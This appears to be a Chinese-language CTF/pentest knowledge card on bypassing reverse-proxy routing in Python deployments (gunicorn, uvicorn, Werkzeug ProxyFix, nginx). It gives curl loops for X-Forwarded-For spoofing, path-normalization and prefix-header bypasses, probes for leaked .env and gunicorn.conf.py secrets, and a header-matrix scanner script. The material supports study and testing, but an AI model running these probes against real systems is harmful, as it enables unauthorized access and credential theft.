---
title: Python 部署层与代理路由绕过
categories: ["web"]
topics: ["gunicorn", "uvicorn", "nginx", "wsgi", "proxy"]
signals: ["X-Forwarded-For 伪造", "SCRIPT_NAME 前缀", "nginx alias", "TrustedHostMiddleware", "gunicorn.conf.py"]
load_when: "应用本身看不出洞但存在反向代理/多跳路由；遇到 403 与 200 交替、限流按 IP 失效、前缀路径 404、配置文件名可下载时加载"
---

> **适用版本**：gunicorn 20–25、uvicorn 0.23–0.35、Werkzeug 2.2–3.1、Starlette 0.30–0.47、nginx 1.18–1.27
> **最后更新**：2026-12-06
> **覆盖**：`SCRIPT_NAME`/`PATH_INFO` 差异绕过、`ProxyFix` 位数误配、uvicorn `--proxy-headers` 与 `--forwarded-allow-ips`、`TrustedHostMiddleware`、`X-Original-URL` 类头、nginx `proxy_pass` 斜杠与 `alias`、uWSGI `uwsgi_params`、配置泄露
> **参考**：gunicorn/uvicorn/Werkzeug/Starlette 配置与源码，nginx 文档，见文末「参考来源」

**目录**

- 识别与 Triage
- 核心知识点
- 攻击链与解题流程
- 常见变体与绕过
- 工具与脚本模板
- 易错点与验证
- 进阶方向
- 参考来源

## 识别与 Triage

部署层漏洞的共性：应用代码没错，但「前端看到的 URL」与「后端看到的 URL/IP」不是同一个东西。最常见的四个落点是：客户端可控的 `X-Forwarded-For` 被当真实 IP（限流、审计、IP 白名单失效）；`SCRIPT_NAME` 或 `root_path` 与 `PATH_INFO` 的拼接在中间件里被二次解释（鉴权中间件看到 `/public/x`，路由看到 `/admin/x`）；nginx 的 `proxy_pass`/`alias` 在斜杠处理上与直觉不同；信任类头（`X-Original-URL`、`X-Rewrite-URL`、`X-Forwarded-Prefix`）只在某一跳生效。

第一信号清单：`X-Forwarded-For` 在响应里被回显为客户端 IP；`/metrics`、`/health`、`/debug` 只在前端 404、带前缀时 200；同一资源 `/admin` 与 `//admin`、`/admin/` 结果不一致；403 页面来自 nginx 而 200 来自应用；限流计数随 `X-Forwarded-For` 变化；`/gunicorn.conf.py`、`/.env`、`/Dockerfile` 返回 200。

```bash
# 指纹：前端是谁、应用是谁
curl -s -D - -o /dev/null https://t.example.com/ | grep -Ei 'server:|x-powered-by|via'
curl -s -o /dev/null -w 'metrics:%{http_code}\n' https://t.example.com/metrics
# 路径归一化差异矩阵
for p in /admin /admin/ //admin /admin/. /admin/.. /%61dmin /admin%2f /./admin /admin;/; do
  printf '%-14s ' "$p"; curl -s -o /dev/null -w '%{http_code}\n' "https://t.example.com$p"; done
```

「现象→推断」：

| 现象 | 推断 |
| --- | --- |
| 换 `X-Forwarded-For` 就能重置限流计数 | 后端 `NUM_PROXIES` 未设或 `ProxyFix` 位数错，IP 完全由客户端定 |
| `/admin` 403 而 `//admin` 200 | 前端用 `$uri` 匹配、后端 `PATH_INFO` 未归一化 |
| 带 `X-Forwarded-Prefix: /admin` 后内部页 200 | 后端把前缀头当 `SCRIPT_NAME`，鉴权中间件按前缀放行 |
| `/metrics` 只在 `Host: internal` 时 200 | 默认 server block 劫持或 `TrustedHostMiddleware` 白名单过宽 |
| `Location` 少了 `/api` 前缀 | `SCRIPT_NAME` 为空，`url_for`/`reverse` 生成相对根路径 |
| `/static/app.js` 404 而 `/staticapp.js` 200 | `alias` 结尾缺斜杠，前缀被直接拼接 |
| `proxy_pass` 后带斜杠的 location 拿到无前缀路径 | nginx 剥掉了 location 前缀，后端按根路径鉴权 |
| 大包到前端 413、到后端 500 | 两跳的 body 上限不一致，绕过点在前端之外 |

## 核心知识点

### `SCRIPT_NAME` 与 `PATH_INFO`

WSGI 里一个请求路径被拆成两段：`SCRIPT_NAME` 是本应用被挂载的前缀，`PATH_INFO` 是其后剩余部分；PEP 3333 要求服务器把**解码后**的路径放进 `PATH_INFO`。反向代理若把 `/api/users` 整体改成 `/users` 转发、又不设置 `SCRIPT_NAME`，后端框架生成的 URL 就会丢掉 `/api`；反过来，若后端把 `SCRIPT_NAME` 参与路由拼接，攻击者用一个可控的 `X-Forwarded-Prefix` 就能让「中间件看到的路径」与「路由匹配的路径」错开。

```python
# werkzeug：SCRIPT_NAME 来自 environ，PATH_INFO 是解码后的剩余路径
from werkzeug.wsgi import get_path_info          # 解码 PATH_INFO
from werkzeug.middleware.dispatcher import DispatcherMiddleware
app = DispatcherMiddleware(root, {"/api": api_app})   # SCRIPT_NAME 由 dispatcher 设置
```

关键是 `%2f`：服务器在填 `PATH_INFO` 前会把 `%2f` 解码成 `/`，而前端 WAF 往往匹配**原始** URL。于是 `/admin%2fsecret` 对 WAF 是「未匹配 /admin」，对后端是 `/admin/secret`。同一类差异还有 `//`、`/.`、`/..`、`;` 路径参数与大小写。

### `ProxyFix` 的位数语义

`ProxyFix(app, x_for=1, x_proto=1, x_host=0, x_port=0, x_prefix=0)` 的每个参数表示「信任第几跳」。`_get_real_value(trusted, value)` 先 `parse_list_header(value)`，再取 `values[-trusted]`——**从右往左数**，数量不足则返回 `None` 并保留原值。所以：

```python
# nginx 一跳：客户端 -> nginx -> app
ProxyFix(app, x_for=1, x_host=1)     # 取 XFF 最右一个 = nginx 观测到的客户端
# 若 nginx 用 $proxy_add_x_forwarded_for 且 CDN 在前
ProxyFix(app, x_for=2)               # 取右起第二个，避免 CDN 段被伪造
```

误配的两种后果：`x_for=0` 时完全不看 XFF，但仍看 `x_proto`/`x_host`，`X-Forwarded-Host` 可改写 `HTTP_HOST` 进而污染 `url_for(_external=True)`；`x_for` 过大（如 5）时 `values[-5]` 取到客户端自己写的那一段，等于把 IP 决定权交给攻击者。**Werkzeug 3.2 起 `SERVER_NAME`/`SERVER_PORT` 不再被 `ProxyFix` 修改**，老文章里「ProxyFix 会改 SERVER_NAME」的行为只对旧版本成立。

### uvicorn 与 `--proxy-headers`

uvicorn 的 `proxy_headers` **默认就是 `True`**，`forwarded_allow_ips` 默认取环境变量 `FORWARDED_ALLOW_IPS`，缺省 `"127.0.0.1,::1"`；它装载的是 Starlette 的 `ProxyHeadersMiddleware(app, trusted_hosts=forwarded_allow_ips)`。也就是说：直连（无代理）时默认配置安全，因为对端是真实客户端 IP 不在信任列表；但**一旦前面加了代理、又把 `FORWARDED_ALLOW_IPS` 设成 `*`**（很多容器镜像这么干），任何客户端都能用 `X-Forwarded-For` 重写 `scope["client"]`，IP 白名单、限流、审计一起失效。`root_path` 默认 `""`，与代理的前缀转发配合不当同样会造成上一节的路径错位。

### `TrustedHostMiddleware`

`TrustedHostMiddleware(app, allowed_hosts=None, www_redirect=True)` 在 `allowed_hosts is None` 时等价于 `["*"]`——**不配置即不设防**。它会 `parse_host_header` 后做精确或 `*.example.com` 通配匹配，非法 Host 返回 `PlainTextResponse("Invalid host header", status_code=400)`；`www_redirect=True` 时若 `"www." + host` 命中白名单，会返回一个由 Host 头驱动的 301 重定向。它在 uvicorn 里不是默认中间件，需要自己加。

### 信任类头只在一跳生效

`X-Original-URL`、`X-Rewrite-URL`、`X-Forwarded-Prefix` 都不是标准头：nginx/uwsgi/gunicorn 只在明确配置时处理，应用也不认。问题出在**前后端不一致**——前端按 `X-Original-URL` 做「内部重写」判断，应用却用它做路由；或 gunicorn 的 `forwarder_headers` 默认含 `SCRIPT_NAME,PATH_INFO`，`forwarded_allow_ips` 内的对端可直接把这些头写进 WSGI environ。

### nginx：`proxy_pass` 的斜杠与 `alias`

`proxy_pass` 的 URI 部分决定是否替换 location 前缀：`location /api/ { proxy_pass http://be/; }` 会把 `/api/x` 转发成 `/x`（剥前缀）；`proxy_pass http://be;`（无斜杠）转发成 `/api/x`（保留前缀）。`location /api/ { proxy_pass http://be/v2/; }` 则把前缀替换成 `/v2/`。忘了斜杠或多写斜杠，就会让后端的路由与鉴权按另一套路径判定——最常见的是「前端 `location /admin/` 做了 IP 限制，`proxy_pass` 剥了 `/admin` 后，后端把请求当成普通 `/`」。

`alias` 与 `root` 的区别：`root` 拼完整 URI，`alias` 用配置值替换匹配到的 location 前缀。`location /static { alias /var/www/static/; }`（location 无尾斜杠、alias 有）对 `/static/app.js` 命中时替换结果是 `/var/www/static//app.js`；反过来 `location /static/` + `alias /var/www/static`（alias 无尾斜杠）会拼出 `/var/www/staticapp.js`——这就是「路径拼错一层」的来源。`merge_slashes` 默认 `on`，`$uri` 已被归一化，`$request_uri` 没有，混用两者做判断即可制造差异。

### 工具与配置泄露

`gunicorn.conf.py` 默认放在**当前工作目录**（`config` 默认 `"./gunicorn.conf.py"`，CWD 自动加载），常写着 `forwarded_allow_ips`、`preload_app`、数据库 DSN、`SECRET_KEY`；`.env`、`Dockerfile`、`docker-compose.yml` 同理。静态目录指到项目根或 `send_file` 可读绝对路径时即可下载——泄露的 `forwarded_allow_ips=*` 立刻把 IP 伪造打开。

## 攻击链与解题流程

### Step 1：拆分链路与指纹

目的：确定「客户端 → ？ → 应用」的跳数与每跳软件，才能判断哪个头被谁信任。

```bash
curl -s -D - -o /dev/null https://t.example.com/ | grep -Ei 'server:|via|x-cache|x-served-by'
curl -s -o /dev/null -w 'ip:%{remote_ip} code:%{http_code}\n' -H 'X-Forwarded-For: 1.2.3.4' https://t.example.com/ip
curl -s -o /dev/null -w 'host-hdr:%{http_code}\n' -H 'X-Forwarded-Host: evil.example' https://t.example.com/
curl -s -o /dev/null -w 'proto:%{http_code}\n' -H 'X-Forwarded-Proto: https' https://t.example.com/
```

失败分支：

- 响应里没有任何代理痕迹：可能直连 uvicorn/gunicorn，转 Step 3 测 IP 头。
- `/ip` 类端点不存在：用「限流计数」或「错误页里的客户端 IP」间接观测。
- `X-Forwarded-Host` 无变化：`x_host=0`，`HTTP_HOST` 未被改写，放弃 Host 污染链。

### Step 2：路径归一化差异矩阵

目的：找「前端判为白名单、后端判为敏感」的写法，或反向的前缀错位。

```bash
for p in '/admin' '//admin' '/./admin' '/admin/.' '/admin/..;/' '/%2fadmin' '/admin%2fusers' \
         '/ADMIN' '/admin.json' '/api/../admin' '/admin%00.txt'; do
  printf '%-16s ' "$p"
  curl -s -o /dev/null -w 'code=%{http_code} size=%{size_download}\n' --path-as-is "https://t.example.com$p"
done
```

失败分支：

- 全部 403/404 且大小一致：前端做了严格归一化，改测大小写与 `;` 参数。
- `--path-as-is` 被 curl 版本拒绝：改用 `curl --path-as-is` 或直接 `printf` 拼接走 `nc`。
- 出现 301 链：跟随一次再看终态，注意 301 目标是否带前缀。

### Step 3：信任头与 IP 伪造

目的：把「IP 白名单/限流/审计」打成无效，得到内部视角或无限重试。

```bash
# 限流是否按 XFF 分桶
for i in $(seq 1 6); do curl -s -o /dev/null -H "X-Forwarded-For: 203.0.113.$i" -w '%{http_code} ' https://t.example.com/login; done; echo
# 内部 IP 白名单
for ip in 127.0.0.1 10.0.0.1 172.16.0.1 192.168.1.1; do
  printf '%-12s ' "$ip"; curl -s -o /dev/null -H "X-Forwarded-For: $ip" -w '%{http_code}\n' https://t.example.com/admin; done
# 多跳伪造（把真值挤到右侧）
curl -s -o /dev/null -H 'X-Forwarded-For: 10.0.0.1, 127.0.0.1, 127.0.0.1' -w '%{http_code}\n' https://t.example.com/admin
```

失败分支：

- 6 次全 429：限流与 XFF 无关（按 session/账号），转凭证喷洒的慢速策略。
- 全部 403 且响应体相同：白名单在 nginx 层用 `$remote_addr`，XFF 到不了，放弃。
- 只有 `127.0.0.1` 有差异：说明后端信任了单跳，可继续用 `X-Forwarded-Host`/`X-Forwarded-Prefix` 组合。

### Step 4：前缀与重写头组合

目的：让后端认为请求落在「受信任前缀」下，或让鉴权中间件与路由看到不同路径。

```bash
for h in 'X-Forwarded-Prefix: /internal' 'X-Script-Name: /internal' 'X-Original-URL: /internal/metrics'; do
  printf '%-40s ' "$h"
  curl -s -o /dev/null -H "$h" -w 'code=%{http_code} size=%{size_download}\n' https://t.example.com/metrics
done
# 双斜杠 + 前缀头同时用
curl -s -o /dev/null -H 'X-Forwarded-Prefix: /admin' -w '%{http_code}\n' 'https://t.example.com//users'
```

失败分支：

- 全部 404 且 size 相同：应用不消费这些头，改测 nginx `alias` 与静态目录。
- 200 但返回默认页：前缀被当作 `SCRIPT_NAME` 只影响生成 URL，看页面里的链接前缀是否变化。
- 403 出现在前端：说明这些头被 nginx 拦了，先在 `//`、`%2f` 上继续。

### Step 5：配置泄露与默认站点

目的：从部署产物拿 `SECRET_KEY`、DSN、`forwarded_allow_ips`，或抢占默认 server block。

```bash
for p in /gunicorn.conf.py /uvicorn.json /.env /Dockerfile /docker-compose.yml /.git/config; do
  code=$(curl -s -o /tmp/o -w '%{http_code}' "https://t.example.com$p")
  [ "$code" = 200 ] && { echo "== $p"; head -20 /tmp/o; }
done
curl -sk -o /dev/null -w 'default-vhost:%{http_code}\n' https://<服务器IP>/ -H 'Host: nonexistent.example'
```

失败分支：

- 全 404：走备份文件（`.bak`/`.swp`/`~`）与静态目录穿越（见 Flask 篇）。
- 默认 vhost 返回 444/直接断连：nginx 配了 `default_server` 拒绝，转 SNI 错配探测。
- 拿到 `gunicorn.conf.py` 但无密钥：看 `preload_app` 与 `worker_class`，`--preload` 下配置在 fork 前加载，改文件可影响所有 worker（**需实测**）。

## 常见变体与绕过

| 变体 | 触发条件 | 要点 |
| --- | --- | --- |
| `X-Forwarded-For` 多值 | 后端 `values[-trusted]` 取错位 | 把伪造值放最左、真值靠右，或反之试探 |
| `X-Forwarded-Host` 污染 | `ProxyFix(x_host=1)` 或直读头 | 改写 `HTTP_HOST` 后开放重定向与重置链接投毒 |
| `X-Forwarded-Prefix` → `SCRIPT_NAME` | ProxyFix `x_prefix` 或 gunicorn `forwarder_headers` | 生成 URL 前缀变化，鉴权按前缀判定即绕过 |
| `X-Original-URL` 只在前端生效 | 网关按该头重写 | 前端 200、应用按原路径鉴权，权限判据分裂 |
| `//admin` 双斜杠 | `merge_slashes` 与后端解析不一致 | 前端白名单未匹配，后端归一化成 `/admin` |
| `%2f` 解码差异 | WSGI `PATH_INFO` 解码、WAF 看原始 URL | 解码后落到 `/admin/x`，WAF 只看到 `/admin%2fx` |
| `;` 路径参数 | Java/Node 常见，Python 视框架 | `/admin;x` 与 `/admin` 在路由层可能等价 |
| nginx `proxy_pass` 剥前缀 | `location /api/` + `proxy_pass http://be/` | 后端看到 `/x`，为 `/` 写的鉴权失效 |
| `alias` 缺尾斜杠 | `location /static` + `alias /var/www/static` | 拼出 `/var/www/staticapp.js`，可读同级目录 |
| 默认 server block | 未配 `default_server` | 用任意 Host 命中第一个 vhost，泄露内部站点 |
| `gunicorn.conf.py` 可下载 | 静态目录指到项目根 | `forwarded_allow_ips`/`SECRET_KEY` 一次全拿 |

## 工具与脚本模板

依赖与版本：

| 工具 | 版本 | 用途 | 备注 |
| --- | --- | --- | --- |
| curl | 7.68+ | 路径矩阵与头注入 | 必须 `--path-as-is` 才发原始路径 |
| Python | 3.9+ | 批量对比与并发计数 | 标准库 `http.client` 足够 |
| requests | 2.31+ | 需要会话/重定向控制 | `allow_redirects=False` |
| nginx | 1.18+ | 本地复现 `proxy_pass`/`alias` 差异 | 用 `nginx -T` 打印合并配置 |

脚本：路径×头矩阵，按响应指纹聚类找差异。

```python
#!/usr/bin/env python3
"""proxy_matrix.py — 路径×头矩阵打指纹，打印与多数派不同的响应。
用法: python proxy_matrix.py https://t.example.com"""
import hashlib, itertools, sys, http.client
from urllib.parse import urlsplit

PATHS = ["/admin", "//admin", "/./admin", "/%61dmin", "/admin%2fusers", "/ADMIN"]
HEADERS = [{}, {"X-Forwarded-For": "127.0.0.1"}, {"X-Forwarded-Prefix": "/admin"},
           {"X-Original-URL": "/admin"}, {"X-Forwarded-Host": "evil.example"}]

def hit(u, path, hdrs):
    conn = (http.client.HTTPSConnection if u.scheme == "https" else http.client.HTTPConnection)(
        u.hostname, u.port, timeout=10)
    try:
        conn.putrequest("GET", path, skip_host=True, skip_accept_encoding=True)
        conn.putheader("Host", u.netloc)
        conn.putheader("User-Agent", "matrix")
        for k, v in hdrs.items():
            conn.putheader(k, v)
        conn.endheaders()
        r = conn.getresponse()
        body = r.read(4096)
        return r.status, len(body), hashlib.sha256(body).hexdigest()[:12]
    except Exception as e:
        return -1, 0, type(e).__name__
    finally:
        conn.close()

if __name__ == "__main__":
    u = urlsplit(sys.argv[1])
    out = {f"{p} {dict(h)}": hit(u, p, h) for p, h in itertools.product(PATHS, HEADERS)}
    major = max({v[:2] for v in out.values()},
                key=lambda t: sum(v[:2] == t for v in out.values()))
    [print(f"{v[0]:>4} len={v[1]:<6} {k}") for k, v in out.items() if v[:2] != major]
```

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| 以为 `ProxyFix` 默认信任全部 XFF | 伪造失败 | 默认 `x_for=1, x_proto=1, x_host=0`，只信任一跳 |
| 认为 `ProxyFix` 会改 `SERVER_NAME` | 老版本文章照抄 | Werkzeug 3.2 起不再修改 `SERVER_NAME`/`SERVER_PORT` |
| 以为 uvicorn 默认不信任代理头 | 直连测不出伪造 | `proxy_headers` 默认 True，但 `forwarded_allow_ips` 默认仅本机 |
| 把 `TrustedHostMiddleware` 当默认开启 | 不配也 400 | `allowed_hosts=None` 等价 `["*"]`，需显式添加 |
| 用 curl 默认模式测 `//admin` | 永远得到同一结果 | 必须 `--path-as-is`，否则 curl 自己归一化 |
| 把 `$uri` 与 `$request_uri` 混用 | 判断与实际转发不一致 | `$uri` 已 `merge_slashes` 归一化，`$request_uri` 原样 |
| 认为 `proxy_pass` 一定保留前缀 | 后端路由 404 | 尾斜杠/URI 部分决定是否替换，逐条比对 `nginx -T` |
| 把 `alias` 与 `root` 当等价 | 静态 404 或越界 | `alias` 替换前缀、`root` 拼接完整 URI |
| 只测一次限流计数 | 误判「不可绕过」 | 换 XFF 前后各打满一次桶，比较 429 出现时机 |
## 进阶方向

- **多跳 `X-Forwarded-*` 语义**：多层代理下 `ProxyFix` 位数与 `NUM_PROXIES` 必须一致，任一层错位即全链可控。
- **ASGI `root_path` 与 `scope["path"]`**：Starlette 的 `path` 已含 `root_path`，中间件再拼一次即双前缀错位。
- **uWSGI `--route-run` 与 `uwsgi_params`**：协议层改写 `PATH_INFO`、`SCRIPT_NAME` 常缺省，组合可绕前缀鉴权。
- **默认 server block 与 SNI 错配**：同一 IP 多 vhost 时用错配 SNI 命中内部站点，**具体行为需实测**。

## 参考来源

- gunicorn 配置文档（`forwarded_allow_ips`、`forwarder_headers`、`proxy_protocol`、`preload_app`）—— https://docs.gunicorn.org/en/stable/settings.html （访问于 2026-12-06）
- uvicorn 部署文档（`--proxy-headers`、`--forwarded-allow-ips`、`--root-path`）—— https://www.uvicorn.org/deployment/ （访问于 2026-12-06）
- Werkzeug 源码 `src/werkzeug/middleware/proxy_fix.py`（`values[-trusted]` 与 `SCRIPT_NAME` 映射）—— https://github.com/pallets/werkzeug/blob/main/src/werkzeug/middleware/proxy_fix.py （访问于 2026-12-06）
- Starlette 源码 `starlette/middleware/trustedhost.py`（`allowed_hosts=None → ["*"]`、`www_redirect`）—— https://github.com/encode/starlette/blob/master/starlette/middleware/trustedhost.py （访问于 2026-12-06）
- nginx 文档：`proxy_pass` 的 URI 替换语义 —— https://nginx.org/en/docs/http/ngx_http_proxy_module.html#proxy_pass （访问于 2026-12-06）
- nginx 文档：`alias` 与 `root` 的前缀替换差异 —— https://nginx.org/en/docs/http/ngx_http_core_module.html#alias （访问于 2026-12-06）
- PEP 3333（`SCRIPT_NAME`/`PATH_INFO` 与 `PATH_INFO` 需解码）—— https://peps.python.org/pep-3333/ （访问于 2026-12-06）
